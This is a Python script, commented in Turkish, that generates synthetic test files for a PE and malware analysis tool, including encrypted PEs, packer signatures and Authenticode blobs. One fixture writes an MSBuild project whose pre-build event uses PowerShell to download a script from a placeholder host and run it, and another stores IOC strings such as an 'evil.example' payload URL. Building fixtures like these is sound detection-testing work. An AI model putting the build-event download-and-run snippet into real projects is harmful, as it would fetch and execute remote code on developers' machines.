#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""AVENGERS_PLUS_HARDCORE test fixture üretici (SADECE test varlıkları —
ürünün kendisi %100 C++; bu yalnızca /tmp altına sentetik test dosyaları üretir).

Üretilen varlıklar:
  pe_min.bin          — minimal geçerli PE32 (temiz taban)
  enc_xor4.bin        — pe_min XOR şifreli (klen=4, faz@40)
  enc_xor7.bin        — pe_min XOR şifreli (klen=7 — faz kaydırmalı)
  enc_add4.bin        — pe_min ADD-SUB şifreli (klen=4)
  carve_host.bin      — gürültü + PNG(IEND) + JPEG(EOI) + ZIP(EOCD) + ELF
  vmp2.bin            — VMP 2.x yapısal deseni (son-5'de ≥3 boş + EP son dolu + 0xE0000060 + H>7.6)
  enigma.bin          — son bölümde 000000'ENIGMA' + sürüm damgası
  vb6_pcode.bin       — bölüm0'da 0x21354256 + P-Code bayrağı
  upx_patched.bin     — konumsal import şekli (LLA/GPA/VP/EP) + bölüm[0] boş
  net472.bin          — .NET (dd[14]≠0) + '.NETFramework,Version=v4.7.2'
  msbuild_mal.bin     — MSBuild build-event + WSH + ağ-indirme XML'i
  lic_trial.bin       — lisans/trial işaretleri
  dosstub_mz.bin      — e_lfanew < 0x50 (stub yok)
  selfmod.bin         — bölüm[0] @0x1000 yazılabilir ∧ EP kapsıyor
  imgbase.bin         — hizasız ImageBase
  ep_beyond.bin       — EP >= SizeOfImage
  authent.bin         — WIN_CERTIFICATE + el yapımı DER SignedData
  msdos.bin           — MZ + CS:IP (MS-DOS EP hesabı)
  diff_a.bin/diff_b.bin — Spinel diff taşınma senaryosu
  yara_host.bin       — IOC dizgileri (gen-yara)
  malware_fam.bin     — malware_analisys aile dizgileri
"""
import os, struct, random, sys

OUT = sys.argv[1] if len(sys.argv) > 1 else "/tmp/aph_tb"
os.makedirs(OUT, exist_ok=True)
rnd = random.Random(42)

def w(name, data):
    with open(os.path.join(OUT, name), "wb") as f:
        f.write(data)

# ---------------------------------------------------------------- minimal PE32
def make_pe(sections, ep_rva, imagebase=0x400000, lfanew=0x80, dll=False,
            opt_flags=0x010F, size_of_image=None, dd14=0, dd4=(0, 0),
            dd1_rva=0, import_desc=None, sec_align=0x1000, file_align=0x200,
            machine=0x14C, subsystem=3):
    """sections: [(name, vsize, rawsize, chars, data)] — raw veri otomatik yerleşir."""
    n = len(sections)
    opt_size = 224
    hdr_end = lfanew + 4 + 20 + opt_size + n * 40
    head = bytearray(hdr_end)
    # DOS
    head[0:2] = b"MZ"
    struct.pack_into("<I", head, 0x3C, lfanew)
    # standart DOS stub (e_lfanew >= 0x80 → stub var)
    stub = b"This program cannot be run in DOS mode.\r\r\n$"
    head[0x40:0x40 + len(stub)] = stub
    # PE
    struct.pack_into("<I", head, lfanew, 0x4550)
    struct.pack_into("<HH", head, lfanew + 4, machine, n)
    struct.pack_into("<I", head, lfanew + 8, 0x6A1B0000)
    # COFF alanları COFF başlangıcından (lfanew+4) itibaren: +16 SizeOfOptionalHeader, +18 Characteristics
    struct.pack_into("<H", head, lfanew + 4 + 16, opt_size)
    chars = 0x2000 if dll else 0x0102
    struct.pack_into("<H", head, lfanew + 4 + 18, chars)
    # Optional PE32
    o = lfanew + 4 + 20
    struct.pack_into("<H", head, o, 0x10B)
    head[o + 2] = 2; head[o + 3] = 25        # linker 2.25
    struct.pack_into("<I", head, o + 4, 0x1000)      # SizeOfCode
    struct.pack_into("<I", head, o + 12, 0x200)     # SizeOfUninitializedData (UPX-yamalı testi için)
    struct.pack_into("<I", head, o + 16, ep_rva)
    struct.pack_into("<I", head, o + 28, imagebase)
    struct.pack_into("<I", head, o + 32, sec_align)
    struct.pack_into("<I", head, o + 36, file_align)
    soi = size_of_image or (0x1000 + 0x1000 * max(1, n))
    struct.pack_into("<I", head, o + 56, soi)
    struct.pack_into("<I", head, o + 60, hdr_end)
    struct.pack_into("<H", head, o + 68, subsystem)
    struct.pack_into("<H", head, o + 70, opt_flags)
    struct.pack_into("<I", head, o + 92, 16)         # NumberOfRvaAndSizes
    dd = o + 96
    if import_desc:
        struct.pack_into("<II", head, dd + 8, import_desc["rva"], 20)
    struct.pack_into("<II", head, dd + 4 * 8, dd4[0], dd4[1])   # security
    if dd14:
        struct.pack_into("<II", head, dd + 14 * 8, dd14, 72)
    # sections — raw dosya hizalı (file_align)
    raw = bytearray(hdr_end)
    rva = 0x1000
    so = lfanew + 4 + 20 + opt_size
    for i, (nm, vs, rs, ch, data) in enumerate(sections):
        s = so + i * 40
        head[s:s + 8] = nm.encode()[:8].ljust(8, b"\0")
        struct.pack_into("<I", head, s + 8, vs)
        struct.pack_into("<I", head, s + 12, rva)
        struct.pack_into("<I", head, s + 16, rs)
        off = len(raw) if rs else 0      # ham verisi yoksa PointerToRawData=0 (VMP/UPX boş bölümleri)
        struct.pack_into("<I", head, s + 20, off)
        struct.pack_into("<I", head, s + 36, ch)
        raw += data
        if len(raw) % file_align:
            raw += b"\0" * (file_align - len(raw) % file_align)
        rva += max(sec_align, (vs + sec_align - 1) // sec_align * sec_align)
    return bytes(head) + bytes(raw[hdr_end:])

# temiz minimal PE: .text + .data + .rsrc
text = bytes(rnd.randrange(256) if i % 3 else 0x90 for i in range(0x400))
data_sec = b"Hello AVENGERS\0" + b"\0" * 0x1F0
rsrc = b"\0" * 0x200
pe_min = make_pe([(".text", 0x400, 0x400, 0x60000020, text),
                  (".data", 0x200, 0x200, 0xC0000040, data_sec),
                  (".rsrc", 0x200, 0x200, 0x40000040, rsrc)], ep_rva=0x1000)
w("pe_min.bin", pe_min)

# ---------------------------------------------------------------- şifreli PE
def crypt_pe(plain, key, mode):
    """faz(p) = (p-40) mod klen — DIE/DosX KPA hizalaması (şifreleyici tarafı)"""
    k = len(key)
    out = bytearray(plain)
    for p in range(len(plain)):
        ph = (p - 40 + k * 64) % k
        if mode == "xor":
            out[p] = plain[p] ^ key[ph]
        elif mode == "add":     # c = p + k → p = c - k
            out[p] = (plain[p] + key[ph]) & 0xFF
    return bytes(out)

# pe_min'in 40..59 arası sıfır olmalı (DOS rezerve) — kontrol
assert pe_min[40:60] == b"\0" * 20, "DOS rezerve alanı sıfır olmalı"
w("enc_xor4.bin", crypt_pe(pe_min, [0x5A, 0xC3, 0x11, 0x7F], "xor"))
w("enc_xor7.bin", crypt_pe(pe_min, [0x9A, 0x31, 0x5C, 0xE2, 0x08, 0x77, 0xD1], "xor"))
w("enc_add4.bin", crypt_pe(pe_min, [0x21, 0x8B, 0x44, 0xF0], "add"))

# ---------------------------------------------------------------- carve host
def png(size_payload=64):
    def chunk(t, d):
        c = struct.pack(">I", len(d)) + t + d
        return c + struct.pack(">I", struct.unpack(">I", b"\0\0\0\0")[0] if False else 0)
    out = b"\x89PNG\r\n\x1a\n"
    out += struct.pack(">I", 13) + b"IHDR" + b"\0" * 13 + b"\0\0\0\0"
    out += struct.pack(">I", size_payload) + b"IDAT" + bytes(rnd.randrange(256) for _ in range(size_payload)) + b"\0\0\0\0"
    out += struct.pack(">I", 0) + b"IEND" + b"\0\0\0\0"
    return out

P = png()
J = b"\xff\xd8\xff\xe0" + bytes(rnd.randrange(256) for _ in range(100)) + b"\xff\xd9"
Z = b"PK\x03\x04" + bytes(rnd.randrange(256) for _ in range(80)) + b"PK\x05\x06" + b"\0" * 18 + b"\x05\x00"
E = b"\x7fELF\x02\x01\x01\x00" + b"\0" * 8 + bytes(rnd.randrange(256) for _ in range(64))
noise = bytes(rnd.randrange(256) for _ in range(512))
host = noise + P + bytes(rnd.randrange(256) for _ in range(37)) + J + noise[:64] + Z + E + noise
w("carve_host.bin", host)

# ---------------------------------------------------------------- VMP2 yapısal
def make_vmp2():
    n = 9
    secs = []
    for i in range(n):
        if i in (4, 5, 6, 8):       # boş bölümler (son 5 içinde ≥3)
            secs.append((f".vmp{i}", 0x1000, 0, 0xE0000060, b""))
        elif i == 7:                # son dolu — EP burada, yüksek entropi
            hot = bytes(rnd.randrange(256) for _ in range(0x400))
            secs.append((".vmp7", 0x400, 0x400, 0xE0000060, hot))
        else:
            code = b"\x90" * 0x400
            secs.append((f".sec{i}", 0x400, 0x400, 0x60000020, code))
    # EP .vmp7 içinde (rva hesapla): bölüm i rva'ları make_pe içinde artar
    # .vmp7 = index 7 → rva = 0x1000 + 7*0x1000
    return make_pe(secs, ep_rva=0x1000 + 7 * 0x1000)

w("vmp2.bin", make_vmp2())

# ---------------------------------------------------------------- Enigma damgası
def make_enigma():
    stamp = b"\x00\x00\x00ENIGMA" + bytes([3, 7]) + struct.pack("<HHHHHH", 2024, 5, 21, 14, 30, 9)
    pad = b"E" * (0x400 - len(stamp))
    text = b"\x90" * 0x400
    return make_pe([(".text", 0x400, 0x400, 0x60000020, text),
                    (".data", 0x200, 0x200, 0xC0000040, b"\0" * 0x200),
                    (".enigma1", 0x400, 0x400, 0xE0000040, stamp + pad)],
                   ep_rva=0x1000)

w("enigma.bin", make_enigma())

# ---------------------------------------------------------------- VB6 P-Code
def make_vb6():
    # imza dword + 0x30'da VA + hedefte +0x20 bayrağı
    blk = bytearray(0x400)
    sig_off = 0x10
    struct.pack_into("<I", blk, sig_off, 0x21354256)
    # VA@+0x30 → .data içinde bir ofsetin VA'sı (imagebase + .data rva + x)
    data_rva = 0x2000
    target_off_in_data = 0x100
    va = 0x400000 + data_rva + target_off_in_data
    struct.pack_into("<I", blk, sig_off + 0x30, va)
    dat = bytearray(0x200)
    struct.pack_into("<I", dat, target_off_in_data + 0x20, 0)   # 0 → P-Code
    return make_pe([(".text", 0x400, 0x400, 0x60000020, bytes(blk)),
                    (".data", 0x200, 0x200, 0xC0000040, bytes(dat))], ep_rva=0x1000)

w("vb6_pcode.bin", make_vb6())

# ---------------------------------------------------------------- patched-UPX import şekli
def make_upx_patched():
    # import dizini elle: tek DLL, 4 thunk (LoadLibraryA/GetProcAddress/VirtualProtect/ExitProcess)
    # yerleşim: .idata bölümü, rva 0x3000
    idata = bytearray(0x200)
    dll_name_off = 0x180
    funcs_off = 0x100
    iat_off = 0x80
    # IMAGE_IMPORT_DESCRIPTOR: oft, ts, fc, nameRva, firstThunk
    struct.pack_into("<IIIII", idata, 0, 0x3000 + funcs_off, 0, 0, 0x3000 + iat_off, 0x3000 + dll_name_off)
    idata[dll_name_off:dll_name_off + 12] = b"KERNEL32.DLL\0"
    names = [b"LoadLibraryA\0", b"GetProcAddress\0", b"VirtualProtect\0", b"ExitProcess\0"]
    # INT/IAT girdileri: RVA → hint(2B) + isim — isim blokları 0x1C0'tan itibaren
    def name_rva(i):
        return 0x3000 + 0x1C0 + sum(len(x) + 2 for x in names[:i])
    no = funcs_off
    for i in range(len(names)):
        struct.pack_into("<I", idata, no, name_rva(i))
        struct.pack_into("<I", idata, iat_off + i * 4, name_rva(i))
        no += 4
    struct.pack_into("<I", idata, no, 0)
    struct.pack_into("<I", idata, iat_off + 16, 0)
    curoff = 0x1C0
    for nm in names:
        idata[curoff:curoff + 2] = b"\x00\x00"          # hint
        idata[curoff + 2:curoff + 2 + len(nm)] = nm
        curoff += 2 + len(nm)
    # INT de dolsun (OriginalFirstThunk dizisi zaten funcs_off'ta)
    # bölüm[0] boş (rawsize=0) — UPX-yamalı deseni
    return make_pe([("UPX0", 0x1000, 0, 0xE0000080, b""),
                    ("UPX1", 0x400, 0x400, 0xE0000060, b"\x90" * 0x400),
                    (".idata", 0x200, 0x200, 0xC0000040, bytes(idata)),
                    (".rsrc", 0x200, 0x200, 0x40000040, b"\0" * 0x200)],
                   ep_rva=0x1000, import_desc={"rva": 0x3000})

w("upx_patched.bin", make_upx_patched())

# ---------------------------------------------------------------- .NET hedef framework
def make_net():
    text = b"\x90" * 0x400
    marker = b".NETFramework,Version=v4.7.2\0"
    d = bytearray(0x400)
    d[0:len(marker)] = marker
    # COR20 başlığı da koy (BSJB'siz — runtime sürümü boş kalır, dd[14] isDotNet'i açar)
    c20 = bytearray(72)
    struct.pack_into("<I", c20, 16, 0x00000001)  # ILONLY
    return make_pe([(".text", 0x400, 0x400, 0x60000020, text),
                    (".rsrc", 0x400, 0x400, 0x40000040, bytes(d))],
                   ep_rva=0x1000, dd14=0x2000, opt_flags=0x010F + 0x8)

w("net472.bin", make_net())

# ---------------------------------------------------------------- MSBuild kötücülü
msb = b"""<?xml version="1.0" encoding="utf-8"?>
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Build">
    <PreBuildEvent>powershell -nop -c "IEX(New-Object Net.WebClient).DownloadFile('http://x.example/p.ps1','c:\\temp\\p.ps1')"</PreBuildEvent>
    <Exec Command="cmd /c c:\\temp\\p.ps1" />
  </Target>
</Project>
"""
w("msbuild_mal.bin", msb)

# ---------------------------------------------------------------- lisans katmanı
# DIE scanForLicensingSystems .NET/Native PE bağlamında çalışır → PE içinde dize
lic_data = b"trial version\x00activation key\x00your license\x00full version\x00purchase now\x00register code\x00serial number\x00valid user\x00" + b"\x00" * 0x100
w("lic_trial.bin", make_pe([(".text", 0x400, 0x400, 0x60000020, b"\x90" * 0x400),
                            (".data", 0x200, 0x200, 0xC0000040, lic_data)], ep_rva=0x1000))

# ---------------------------------------------------------------- anomaliler
def make_anom(lfanew=0x80, imagebase=0x400000, ep_rva=0x1000, soi=None, sec0=None, dos_stub=True):
    if sec0 is None:
        sec0 = (".text", 0x400, 0x400, 0x60000020, b"\x90" * 0x400)
    secs = [sec0, (".data", 0x200, 0x200, 0xC0000040, b"\0" * 0x200)]
    return make_pe(secs, ep_rva=ep_rva, lfanew=lfanew, imagebase=imagebase,
                   size_of_image=soi, dll=False)

w("dosstub_mz.bin", make_anom(lfanew=0x44))     # e_lfanew=0x44 < 0x50 → stub yok anomalisi
# self-modifying: bölüm[0] @0x1000 + WRITE + EP içinde
w("selfmod.bin", make_anom(sec0=(".text", 0x400, 0x400, 0x80000020 | 0x20000000 | 0x20, b"\x90" * 0x400)))
w("imgbase.bin", make_anom(imagebase=0x401234))  # 64K hizalı değil
w("ep_beyond.bin", make_anom(ep_rva=0x100000, soi=0x3000))

# ---------------------------------------------------------------- Authenticode
def der_len(n):
    if n < 0x80:
        return bytes([n])
    b = []
    while n:
        b.insert(0, n & 0xFF)
        n >>= 8
    return bytes([0x80 | len(b)]) + bytes(b)

def tlv(tag, payload):
    return bytes([tag]) + der_len(len(payload)) + payload

def make_authenticode():
    # Name (RDN): CN=AVENGERS Test Signer
    def name_seq(cn):
        atv = tlv(0x30, tlv(0x06, bytes([0x55, 0x04, 0x03])) + tlv(0x0C, cn.encode()))
        return tlv(0x30, tlv(0x31, atv))
    issuer = name_seq("AVENGERS Test CA")
    subject = name_seq("AVENGERS Test Signer")
    validity = tlv(0x30, tlv(0x17, b"250101000000Z") + tlv(0x18, b"350101000000Z"))
    serial = tlv(0x02, bytes([0x01, 0x02, 0x03, 0x04]))
    sigalg = tlv(0x30, tlv(0x06, bytes([0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x01, 0x0B])) + tlv(0x05, b"\0"))
    tbs = tlv(0x30, tlv(0xA0, tlv(0x02, b"\x02")) + serial + sigalg + issuer + validity + subject)
    cert = tlv(0x30, tbs + sigalg + tlv(0x03, b"\x00" + b"\xAB" * 16))
    certs = tlv(0xA0, cert)
    sid = tlv(0x30, issuer + serial)   # IssuerAndSerialNumber
    signer = tlv(0x30, tlv(0x02, b"\x01") + sid + sigalg + tlv(0x04, b"\xCD" * 8))
    signers = tlv(0x31, signer)
    sd = tlv(0x30, tlv(0x02, b"\x01") + tlv(0x31, b"") + tlv(0x30, tlv(0x06, bytes([0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x07, 0x01]))) + certs + signers)
    ci = tlv(0x30, tlv(0x06, bytes([0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x07, 0x02])) + tlv(0xA0, sd))
    # WIN_CERTIFICATE
    wc = struct.pack("<I", 8 + len(ci)) + struct.pack("<H", 0x0200) + struct.pack("<H", 0x0002) + ci
    wc += b"\x00" * ((8 - len(wc) % 8) % 8)
    text = b"\x90" * 0x400
    pe = make_pe([(".text", 0x400, 0x400, 0x60000020, text),
                  (".data", 0x200, 0x200, 0xC0000040, b"\0" * 0x200)],
                 ep_rva=0x1000)
    # güvenlik dizini: rva = dosya ofseti; blob'u sona ekleyip dd[4] işaretle
    pe = bytearray(pe)
    off = len(pe)
    dd = 0x80 + 4 + 20 + 96
    struct.pack_into("<II", pe, dd + 4 * 8, off, len(wc))
    return bytes(pe) + wc

w("authent.bin", make_authenticode())

# ---------------------------------------------------------------- MS-DOS EP
def make_msdos():
    b = bytearray(0x100)
    b[0:2] = b"MZ"
    struct.pack_into("<H", b, 0x08, 4)       # e_cparhdr = 4 → header 64 bayt
    struct.pack_into("<H", b, 0x0E, 0x10)    # e_ss... aslında CS @0x16, IP @0x14
    struct.pack_into("<H", b, 0x14, 0x0004)  # e_ip
    struct.pack_into("<H", b, 0x16, 0x0001)  # e_cs → EP = 64 + (1<<4) + 4 = 84
    b[84:92] = b"\xB4\x09\xBA\x0C\x01\xCD\x21\xC3"   # mov ah,9 ... int 21h
    return bytes(b)

w("msdos.bin", make_msdos())

# ---------------------------------------------------------------- Spinel diff
BS = 4096
A = bytearray(BS * 8)
rnd_bytes = lambda n: bytes(rnd.randrange(256) for _ in range(n))
for i in range(8):
    A[i * BS:(i + 1) * BS] = rnd_bytes(BS)
Bf = bytearray(BS * 9)
Bf[0:BS * 4] = A[0:BS * 4]                      # 4 özdeş
Bf[BS * 4:BS * 6] = A[BS * 6:BS * 8]            # 2 taşınmış
Bf[BS * 6:BS * 8] = rnd_bytes(BS * 2)           # 2 değişmiş
Bf[BS * 8:BS * 9] = rnd_bytes(BS)               # 1 eklenmiş
w("diff_a.bin", bytes(A))
w("diff_b.bin", bytes(Bf))

# ---------------------------------------------------------------- gen-yara IOC
w("yara_host.bin", b"https://evil.example/payload\x00HKEY_LOCAL_MACHINE\\Software\\Bad\x00C:\\Users\\x\\run.exe\x00virtualalloc\x00aes-256\x00" + b"\x90" * 128)

# ---------------------------------------------------------------- malware ailesi
# tablodan bilinen bir aile dizgisi — Laturo (kural 1): sabit dizgiler
w("malware_fam.bin", b"cmd.exe /c ping 127.0.0.1\x00\\RapidLoader\\\x00loader/gate.php\x00logs=%s\x00" + b"\x90" * 128)

print("OK — fixtures:", len(os.listdir(OUT)), "→", OUT)
